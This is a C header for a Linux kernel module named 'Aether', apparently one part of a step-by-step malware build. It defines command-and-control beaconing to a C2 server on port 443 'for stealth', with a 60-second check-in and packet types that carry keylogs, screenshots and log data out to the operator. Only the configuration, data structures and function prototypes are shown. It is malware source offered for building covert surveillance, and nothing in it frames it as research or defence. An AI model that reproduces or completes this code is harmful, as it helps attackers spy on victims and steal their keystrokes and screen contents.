#ifndef AETHER_NETWORK_H
#define AETHER_NETWORK_H

#include <linux/socket.h>
#include <linux/net.h>
#include <linux/in.h>
#include <linux/skbuff.h>
#include "crypto.h" // We'll define this next

// Configuration
#define BEACON_INTERVAL_SEC 60 // Check-in every 60 seconds
#define MAX_PAYLOAD_SIZE 4096    // Max data per packet
#define C2_SERVER_IP "192.168.1.100" // Your Command Center IP
#define C2_SERVER_PORT 443         // HTTPS port for stealth

// Packet Types
typedef enum {
    PKT_HEARTBEAT = 0,
    PKT_LOG_DATA,
    PKT_SCREENSHOT,
    PKT_KEYLOG
} packet_type_t;

// Beacon Structure
typedef struct {
    uint64_t timestamp;
    packet_type_t type;
    uint32_t data_len;
    char data[MAX_PAYLOAD_SIZE];
} beacon_payload_t;

// Function prototypes
int network_init(void);
void network_cleanup(void);
int send_beacon(packet_type_t type, const char *data, uint32_t len);

#endif /* AETHER_NETWORK_H */